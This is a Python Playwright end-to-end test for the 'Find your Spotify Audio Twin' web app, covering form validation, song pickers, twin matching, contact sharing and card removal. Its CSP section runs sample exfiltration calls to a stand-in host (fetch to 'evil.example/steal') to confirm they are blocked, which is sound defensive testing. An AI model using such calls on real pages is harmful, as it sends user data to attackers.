"""One person's whole journey through the real page (headless Chromium), talking to the real Code.gs through the mock.
Other people are added straight through the API. Run: python3 tests/test_site.py"""
import hashlib, json, re
from common import *
from playwright.sync_api import sync_playwright

with Servers(), sync_playwright() as p:
    b = launch(p)
    ctx = b.new_context(viewport={'width': 390, 'height': 844}, device_scale_factor=2, locale='en-IN', permissions=['clipboard-read', 'clipboard-write'])
    ctx.add_init_script("Object.defineProperty(navigator, 'share', {value: undefined, configurable: true, writable: true});")
    wire = Wire()
    wire_context(ctx, wire)
    page = ctx.new_page()
    errors = []
    page.on('pageerror', lambda e: errors.append(str(e)))
    page.on('console', lambda m: errors.append(m.text) if m.type == 'error' else None)
    msg = lambda: page.inner_text('#msg')
    bad_focus = lambda fid: page.get_attribute('#' + fid, 'aria-invalid') == 'true' and active(page) == fid

    # ---------- first look ----------
    page.goto(WEB + '/index.html')
    check('title', page.title() == 'Find your Spotify Audio Twin')
    check('setup banner hidden when the URL is configured', page.locator('#setup').is_hidden())
    check('my country is guessed from the browser language', page.input_value('#myCc') == 'IN')
    check('country lists are complete', page.locator('#twCc option').count() > 230)
    check('my own country is greyed out on the twin side', opt_disabled(page, '#twCc', 'IN'))
    check('results and empty panel hidden on a phone at the start', page.locator('#results').is_hidden() and page.locator('#empty').is_hidden())
    check('button label', page.inner_text('#go') == 'Find my twin')
    check('vibe-coded footer asks real devs for help and links the repo', 'vibe coded' in page.inner_text('.foot') and page.get_attribute('.vibe a', 'href').startswith('https://github.com/arceas71/arceas71'))
    check('outbound link is noopener', 'noopener' in page.get_attribute('.vibe a', 'rel'))
    page.screenshot(path=OUT + '/form-top-mobile.png')

    # ---------- CSP is really enforced ----------
    page.evaluate("var s=document.createElement('script');s.textContent='window.__inl=1';document.body.appendChild(s);s.remove()")
    check('inline script blocked by CSP', page.evaluate('window.__inl') is None)
    page.evaluate("new Image().src='https://evil.example/x.png'")
    r = page.evaluate("fetch('https://evil.example/steal').then(()=>'sent').catch(()=>'blocked')")
    check('fetch to other origins blocked', r == 'blocked')
    page.wait_for_timeout(200)
    v = page.evaluate('window.__csp')
    check('CSP reports script, img and connect violations', any(x.startswith('script-src') for x in v) and any('evil.example/x.png' in x for x in v) and any('connect-src' in x for x in v), v)
    page.evaluate('window.__csp.length=0')

    # ---------- validation ----------
    page.click('#go')
    check("twin's country required, field flagged and focused", 'twin' in msg().lower() and bad_focus('twCc'), msg())
    page.select_option('#twCc', 'JP')
    check('twin country is greyed out on my side', opt_disabled(page, '#myCc', 'JP') and not opt_disabled(page, '#myCc', 'IN'))
    page.click('#go')
    check('twin city required', 'city' in msg().lower() and bad_focus('twCity'), msg())
    page.fill('#twCity', 'osaka.com'); page.click('#go')
    check('link in a city rejected', 'city' in msg().lower() and bad_focus('twCity'), msg())
    page.fill('#twCity', 'Osaka')
    page.fill('#twAge', 'ab')
    check('age box only takes digits', page.input_value('#twAge') == '')
    page.fill('#twAge', '17'); page.click('#go')
    check('age under 18 rejected', 'Ages are 18 to 99' in msg() and bad_focus('twAge'), msg())
    page.fill('#twAge', '27'); page.select_option('#twSign', 'gemini')
    page.fill('#myCity', '  '); page.click('#go')
    check('my city required', bad_focus('myCity'), msg())
    page.fill('#myCity', 'Mumbai'); page.fill('#myAge', '25'); page.select_option('#mySign', 'leo')
    page.click('#go')
    check('contact required', 'contact' in msg().lower() and bad_focus('contact'), msg())
    page.fill('#contact', 'http://x.co'); page.click('#go')
    check('link as contact rejected', 'No links' in msg(), msg())
    page.fill('#contact', '@arceas_test'); page.click('#go')
    check('18+ box required', '18' in msg() and bad_focus('adult'), msg())
    page.check('#adult')
    page.evaluate("var s = document.getElementById('myCc'); s.value = 'JP'")
    page.click('#go')
    check('same country on both sides rejected', 'another country' in msg() and bad_focus('myCc'), msg())
    page.evaluate("var s = document.getElementById('myCc'); s.value = 'IN'; s.dispatchEvent(new Event('change'))")

    # ---------- gift song picker ----------
    page.fill('#giftSearch', 'star')
    page.wait_for_selector('#giftSearch-list .opt:not([aria-disabled="true"])')
    check('combobox is expanded and has a listbox', page.get_attribute('#giftSearch', 'aria-expanded') == 'true' and page.get_attribute('#giftSearch-list', 'role') == 'listbox')
    page.keyboard.press('ArrowDown')
    check('active option is announced', page.get_attribute('#giftSearch', 'aria-activedescendant') == 'giftSearch-opt-0' and page.get_attribute('#giftSearch-opt-0', 'aria-selected') == 'true')
    page.keyboard.press('Enter')
    check('gift song added with the keyboard', titles(page, 'giftMount') == ['Starboy'], titles(page, 'giftMount'))
    check('Enter in a search box never submits the form', page.locator('#results').is_hidden())
    check('gift box locks after one song', page.is_disabled('#giftSearch') and page.get_attribute('#giftSearch', 'placeholder') == 'Song added')
    page.click('[aria-label="Remove Starboy"]')
    check('removing it frees the box and refocuses it', titles(page, 'giftMount') == [] and page.is_enabled('#giftSearch') and active(page) == 'giftSearch', active(page))
    pick(page, 'giftSearch', 'star', 'Starboy')
    check('picking with the mouse works too', titles(page, 'giftMount') == ['Starboy'])

    # ---------- top songs picker ----------
    page.fill('#topSearch', 'blind')
    page.wait_for_selector('#topSearch-list .opt:not([aria-disabled="true"])')
    check('radio-edit duplicate collapsed into one result', page.locator('#topSearch-list .opt').count() == 1, page.locator('#topSearch-list .opt').count())
    page.keyboard.press('Escape')
    check('Escape closes the suggestions', page.locator('#topSearch-list').is_hidden() and page.get_attribute('#topSearch', 'aria-expanded') == 'false')
    page.fill('#topSearch', '')
    pick(page, 'topSearch', 'blind', 'Blinding')
    pick(page, 'topSearch', 'blind', 'Blinding')
    check('same song twice is refused politely', 'already' in msg() and titles(page, 'topMount') == ['Blinding Lights'] and page.input_value('#topSearch') == '', msg())
    pick(page, 'topSearch', 'levit', 'Levitating'); pick(page, 'topSearch', 'espresso', 'Espresso')
    check('three top songs', titles(page, 'topMount') == ['Blinding Lights', 'Levitating', 'Espresso'], titles(page, 'topMount'))
    check('counter hint', '3 / 5' in page.inner_text('#topSearch-hint'), page.inner_text('#topSearch-hint'))
    page.fill('#topSearch', 'kanave')
    page.wait_for_function("() => { const o = document.querySelector('#topSearch-list .opt .t'); return !!o && o.textContent.includes('Kanave'); }")
    page.keyboard.press('ArrowDown'); page.keyboard.press('Enter')
    check('a song sold only in my country is found through the fallback store', titles(page, 'topMount')[-1:] == ['Kanave Kanave'], titles(page, 'topMount'))
    page.locator('#topMount button', has_text="Can't find it").click()
    check('add-by-hand opens with the title focused', page.locator('#topSearch-manual').is_visible() and active(page) == 'topSearch-mt', active(page))
    page.locator('#topSearch-manual button', has_text='Add song').click()
    check('add-by-hand needs both fields', 'both a title and an artist' in msg(), msg())
    page.fill('#topSearch-mt', 'My Own Song'); page.keyboard.press('Enter')
    check('Enter moves on to the artist box', active(page) == 'topSearch-ma', active(page))
    page.fill('#topSearch-ma', 'Me'); page.keyboard.press('Enter')
    check('hand-added song appears and the form closes', titles(page, 'topMount')[-1:] == ['My Own Song'] and page.locator('#topSearch-manual').is_hidden(), titles(page, 'topMount'))
    check('top list locks at five', len(titles(page, 'topMount')) == 5 and page.is_disabled('#topSearch') and 'top 5' in page.get_attribute('#topSearch', 'placeholder'))
    page.click('[aria-label="Remove My Own Song"]'); page.click('[aria-label="Remove Kanave Kanave"]')
    check('back to three, box usable again', titles(page, 'topMount') == ['Blinding Lights', 'Levitating', 'Espresso'] and page.is_enabled('#topSearch'), titles(page, 'topMount'))
    page.screenshot(path=OUT + '/form-filled-mobile.png', full_page=True)

    # ---------- other people are already there ----------
    bob_s, bob_pid = seed(side('JP', 'Osaka', 27, 'gemini'), side('IN', 'Mumbai', 25, 'leo'), '@bob_osaka', gift='Levitating', tops=['Starboy', 'Heat Waves'])
    # cara: my card describes her (city, age fit; her sign does not). Her own twin card is about someone in Pune, so it is not about me.
    cara_s, cara_pid = seed(side('JP', 'Osaka-shi', 27, 'cancer'), side('IN', 'Pune', 25), '@cara_jp')
    # eve: her card could be about me (gift song fits) but her twin lives in Pune, not my city. My card is not about her at all.
    eve_s, eve_pid = seed(side('FR', 'Paris'), side('IN', 'Pune'), '@eve_paris', gift='Blinding Lights')
    # dan: nothing to do with me, in either direction
    dan_s, dan_pid = seed(side('FR', 'Paris'), side('DE', 'Berlin'), '@dan_paris')

    # ---------- find the twin ----------
    page.click('#go')
    page.wait_for_selector('#cands .cand')
    idle(page)
    check('results appear and the form stays', page.locator('#results').is_visible() and page.locator('#f').is_visible())
    check('best first: strong, good, possible', tiers(page) == ['Strong match', 'Good match', 'Possible match'], tiers(page))
    check('count and label', page.inner_text('#big') == '3' and 'possible twins' in page.inner_text('#bigText') and 'strong match' in page.inner_text('#bigText'), page.inner_text('#bigText'))
    c = [page.locator('#cands .cand').nth(i) for i in range(3)]
    txt0 = c[0].inner_text()
    check('strong card: all eight clues match and read as four lines, none contradict', c[0].locator('.clues li.ok').count() == 4 and c[0].locator('.clues li.no').count() == 0
          and all(w in txt0 for w in ['Both cities match', 'Both gift songs match', 'Both ages match', 'Both star signs match']), txt0)
    check('good card (my card describes her): two clues match, her sign does not fit', c[1].locator('.clues li.ok').count() == 2 and c[1].locator('.clues li.no').count() == 1
          and "Their star sign isn't the one on your card" in c[1].inner_text() and 'Their city is on your card' in c[1].inner_text(), c[1].inner_text())
    check('possible card (her card describes me): one match, one mismatch, worded the other way round', c[2].locator('.clues li.ok').count() == 1 and c[2].locator('.clues li.no').count() == 1
          and "Your city isn't the one on their card" in c[2].inner_text() and 'Their gift song is one of your top songs' in c[2].inner_text(), c[2].inner_text())
    shown = page.inner_text('#results').lower()
    check('nothing about other people is shown, only clue results', not any(w in shown for w in ['bob', 'cara', 'pune', 'kyoto', 'paris', '@']), shown)
    saves = wire.of('save')
    my_secret = page.evaluate("JSON.parse(localStorage.getItem('audiotwin.v1')).secret")
    owner = 'o' + hashlib.sha256(my_secret.encode()).hexdigest()
    check('one save, with a browser-made 43-char secret', len(saves) == 1 and re.fullmatch(r'[A-Za-z0-9_-]{43}', saves[0]['s']) is not None and saves[0]['s'] == my_secret)
    blob = json.dumps(wire.bodies)
    check('song titles never leave the browser, only hashes', not any(t in blob for t in ['Starboy', 'Levitating', 'Espresso', 'Blinding']) and re.fullmatch(r'[a-f0-9]{32}', saves[0]['e']['g']) is not None and len(saves[0]['e']['t']) == 3)
    check('the sheet holds a hash of my secret, never the secret', my_secret not in json.dumps(mock('/__dump')) and owner in json.dumps(mock('/__dump')))

    # ---------- update (and the server cooldown) ----------
    page.fill('#contact', '@arceas_new')
    page.click('#go'); idle(page)
    check('server cooldown message reaches the user', 'Slow down' in msg() and 'err' in page.get_attribute('#msg', 'class'), msg())
    check('results stay up after a failed update', page.locator('#cands .cand').count() == 3)
    tick(6)
    page.click('#go'); idle(page)
    check('update goes through, message cleared', msg() == '', msg())
    rows = [r for r in mock('/__dump')[1:] if r and r[0]]
    check('still exactly one row for me (five people in total)', len([r for r in rows if r[0] == owner]) == 1 and len(rows) == 5, (len(rows)))

    # ---------- not them ----------
    page.locator('#cands .cand').nth(2).get_by_role('button', name='Not them').click()
    check('first tap only arms the dismissal', 'Hide for good?' in page.locator('#cands .cand').nth(2).inner_text() and page.locator('#cands .cand').count() == 3)
    page.get_by_role('button', name='Hide for good?').click()
    page.wait_for_function("() => document.querySelectorAll('#cands .cand').length === 2")
    check('dismissed card is gone and the count follows', tiers(page) == ['Strong match', 'Good match'] and page.inner_text('#big') == '2', page.inner_text('#big'))
    check('keyboard focus is not dropped onto the page body', active(page) != 'BODY', active(page))
    check('the server hides it for me too', eve_pid not in [x['pid'] for x in cands_of(my_secret)])
    check('and hides me for them', cands_of(eve_s) == [], cands_of(eve_s))

    # ---------- yes, that's them ----------
    c0 = page.locator('#cands .cand').nth(0)
    c0.get_by_role('button', name="Yes, that's them").click()
    check('asks before sharing my contact', 'Share yours with this person?' in c0.inner_text(), c0.inner_text())
    c0.get_by_role('button', name='Cancel').click()
    check('cancel goes back to the two buttons', c0.get_by_role('button', name="Yes, that's them").count() == 1 and c0.get_by_role('button', name='Not them').count() == 1)
    c0.get_by_role('button', name="Yes, that's them").click()
    c0.get_by_role('button', name='Yes, share').click()
    page.wait_for_function("() => { const s = document.querySelector('#cands .cand .st'); return !!s && s.textContent === 'Waiting for them'; }")
    check('now waiting: no yes-button, no contact shown', c0.get_by_role('button', name="Yes, that's them").count() == 0 and c0.locator('.cv').count() == 0)
    inc = [x for x in cands_of(bob_s) if x['state'] == 'incoming']
    check('bob sees my yes, but not my contact', len(inc) == 1 and 'contact' not in inc[0], inc)
    r = api({'a': 'confirm', 's': bob_s, 'pid': inc[0]['pid']})
    check('bob saying yes completes it and hands him my latest contact', r.get('state') == 'mutual' and r.get('contact') == '@arceas_new', r)
    page.wait_for_selector('#cands .cand .cv', timeout=8000)
    check('I see his contact once it is mutual', page.inner_text('#cands .cand .cv') == '@bob_osaka' and c0.locator('.st').text_content() == 'Matched', c0.inner_text())
    c0.get_by_role('button', name='Copy').click()
    page.wait_for_function("() => /Copied/.test(document.querySelector('#cands .cand .contact-box button').textContent)")
    check('copy puts the contact on the clipboard', page.evaluate('navigator.clipboard.readText()') == '@bob_osaka')
    page.screenshot(path=OUT + '/matched-mobile.png', full_page=True)
    check('no CSP violations during normal use', page.evaluate('window.__csp.length') == 0, page.evaluate('window.__csp'))
    for w in (390, 320, 768):
        page.set_viewport_size({'width': w, 'height': 800}); page.wait_for_timeout(120)
        check('no horizontal overflow at %dpx' % w, page.evaluate('document.documentElement.scrollWidth <= window.innerWidth'), page.evaluate('document.documentElement.scrollWidth'))
    page.set_viewport_size({'width': 390, 'height': 844})

    # ---------- polling ----------
    seed(side('JP', 'Osaka', 27), side('IN', 'Mumbai', 25), '@zed_jp', gift='Heat Waves', tops=['Levitating'])
    page.wait_for_function("() => document.querySelectorAll('#cands .cand').length === 3", timeout=8000)
    check('polling finds a newly added twin by itself', page.inner_text('#big') == '3')
    check('polling uses the cheap "nothing changed" reply', any('v' in x for x in wire.of('status')) and any(r.get('same') is True for r in wire.replies))

    # ---------- share ----------
    page.click('#invite')
    page.wait_for_function("() => /Copied/.test(document.getElementById('status').textContent)")
    clip = page.evaluate('navigator.clipboard.readText()')
    check('share falls back to copying text with a clean page link', 'Audio Twin' in clip and clip.endswith('/index.html'), clip)
    page.evaluate("Object.defineProperty(navigator, 'share', {value: (d) => { window.__shared = d; return Promise.resolve(); }, configurable: true, writable: true})")
    page.click('#invite')
    check('with a share sheet it shares title, text and the url', page.evaluate('window.__shared && window.__shared.url') == WEB + '/index.html')

    # ---------- coming back later ----------
    for i in range(4): seed(side('BR', 'Sao Paulo'), side('DE', 'Berlin'), '@filler%d' % i)
    tick(400)
    page.reload()
    page.wait_for_selector('#cands .cand')
    page.wait_for_function("() => !document.getElementById('joined').hidden")
    mine_form = [page.input_value(x) for x in ('#twCc', '#twCity', '#twAge', '#twSign', '#myCc', '#myCity', '#myAge', '#mySign', '#contact')]
    check('returning visitor: form is filled in again', mine_form == ['JP', 'Osaka', '27', 'gemini', 'IN', 'Mumbai', '25', 'leo', '@arceas_new'] and page.is_checked('#adult'), mine_form)
    check('returning visitor: songs are back', titles(page, 'giftMount') == ['Starboy'] and titles(page, 'topMount') == ['Blinding Lights', 'Levitating', 'Espresso'])
    check('returning visitor: results load by themselves, matched first', page.inner_text('#big') == '3' and page.locator('#cands .cand .st').first.text_content() == 'Matched' and page.inner_text('#go') == 'Update and look again')
    active_rows = len([r for r in mock('/__dump')[1:] if r and r[0]])
    check('people counter shows the real number', page.inner_text('#joined') == '%d people have added their card.' % active_rows, page.inner_text('#joined'))
    check('expiry note uses the server clock (45 days left)', 'expires in 45 days' in page.inner_text('#mineText'), page.inner_text('#mineText'))

    # ---------- remove me ----------
    page.click('#removeMe')
    check('first tap only arms the removal', page.inner_text('#removeMe') == 'Tap again to confirm' and any(r and r[0] == owner for r in mock('/__dump')[1:]))
    page.click('#removeMe')
    page.wait_for_function("() => document.getElementById('results').hidden")
    check('removed from the sheet', not any(r and r[0] == owner for r in mock('/__dump')[1:]))
    check('local entry cleared and panel hidden', page.evaluate("localStorage.getItem('audiotwin.v1')") is None and page.locator('#results').is_hidden())
    check('says so, and the button is back to its first label', 'Removed' in msg() and page.inner_text('#go') == 'Find my twin', msg())
    check('bob no longer sees me', all(x['state'] != 'mutual' for x in cands_of(bob_s)))
    n1 = len(wire.of('status')); page.wait_for_timeout(1500)
    check('polling stops after removal', len(wire.of('status')) == n1)

    real = [e for e in errors if 'Failed to load resource' not in e and 'evil.example' not in e and 'Content Security Policy' not in e and 'net::' not in e]
    check('no unexpected page errors', not real, real)
    check('no CSP violations after the reload either', page.evaluate('window.__csp.length') == 0, page.evaluate('window.__csp'))
    b.close()
print('screenshots:', OUT)
finish()
